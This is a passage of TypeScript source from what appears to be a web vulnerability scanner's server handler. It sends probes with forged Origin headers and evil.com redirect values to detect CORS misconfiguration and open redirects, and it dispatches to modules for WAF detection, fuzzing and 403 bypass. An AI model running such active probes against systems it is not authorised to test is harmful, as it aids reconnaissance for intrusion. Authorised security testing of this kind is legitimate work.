    log(`[ACTIVE] Executing Deep CORS Weaponization Audit...`);
    const u = new URL(url);
    const corsPayloads = [
        'https://evil.com',
        'null',
        `https://${u.hostname}.evil.com`,
        `https://evil.com/${u.hostname}`
    ];

    for (const o of corsPayloads) {
        const r = await safeFetch(url, { headers: { 'Origin': o } });
        if (r) {
            const allowOrigin = r.headers.get('access-control-allow-origin');
            const allowCreds = r.headers.get('access-control-allow-credentials');

            if (allowOrigin === o || allowOrigin === '*') {
                if (allowCreds === 'true') {
                    log(`  └─ [FATAL] Weaponized CORS! Reflects Origin "${o}" with Credentials == True.`);
                } else if (allowOrigin === 'null') {
                    log(`  └─ [CRITICAL] Insecure CORS: Origin explicitly trusts "null". Attacker can trigger via sandboxed iframes.`);
                } else {
                    log(`  └─ [HIGH] Partial CORS leak. Bypassed allow-origin policy using "${o}".`);
                }
            }
        }
    }

    // Advanced Open Redirect Trace Logging
    log(`[ACTIVE] Phase 3: Trace Logging Open Redirect Parameter Injections`);
    const uOR = new URL(url);
    const params = ['next', 'url', 'return', 'redirect', 'to'];
    for (const p of params) {
        uOR.searchParams.set(p, 'https://evil.com');
        const rOR = await safeFetch(uOR.toString(), { redirect: 'manual' });
        if (rOR && [301, 302, 307, 308].includes(rOR.status)) {
            const loc = rOR.headers.get('location');
            if (loc === 'https://evil.com' || loc === 'https://evil.com/') {
                 log(`  └─ [CRITICAL] Open Redirect (SSRF Pivot) detected in URL query parameter: ?${p}=`);
            }
        }
    }

    log(`[DONE] Telemetry logging phase finalized.`);
}

// ─── ENDPOINT HANDLER ───
export const handler = async (req: Request): Promise<Response> => {
    if (req.method === 'OPTIONS') return new Response(null, { headers: corsHeaders });

    try {
        const { featureId, targetUrl, options = {} } = await req.json();
        if (!targetUrl || !featureId) return new Response(JSON.stringify({ error: 'targetUrl and featureId required' }), { status: 400, headers: { ...corsHeaders, 'Content-Type': 'application/json' } });

        const stream = new ReadableStream({
            async start(controller: any) {
                const enc = new TextEncoder();
                const log = (m: string) => { try { controller.enqueue(enc.encode(m + '\n')); } catch { } };
                try {
                    const fns: Record<string, (u: string, l: (m: string) => void, o: any) => Promise<void>> = {
                        'waf': runWafDetection, 'fuzzer': runFuzzer, '403-engine': run403Engine, 'csrf': runCSRFTracker,
                        'nessus': runNessusLoader, 'timestamp': runTimestampInjector, 'cookie': runCookieFetcher,
                        'cms': runCMSScanner, 'rate-limit': runRateLimit, 'captcha': runCaptchaDetector,
                        'jwt': runJwtDetector, 'logger': runLogger,
                    };
                    const fn = fns[featureId];
                    if (fn) await fn(targetUrl, log, options);
                    else log(`[ERROR] Unknown module: ${featureId}`);
                } catch (e: any) { try { controller.enqueue(enc.encode(`[ERROR] ${e.message}\n`)); } catch { } }
                finally { controller.close(); }
            }
        });

        return new Response(stream, { headers: { ...corsHeaders, 'Content-Type': 'text/plain', 'Cache-Control': 'no-cache', 'Connection': 'keep-alive' } });
    } catch (error) {
        return new Response(JSON.stringify({ error: error instanceof Error ? error.message : 'Engine failed' }), { status: 500, headers: { ...corsHeaders, 'Content-Type': 'application/json' } });
    }
}
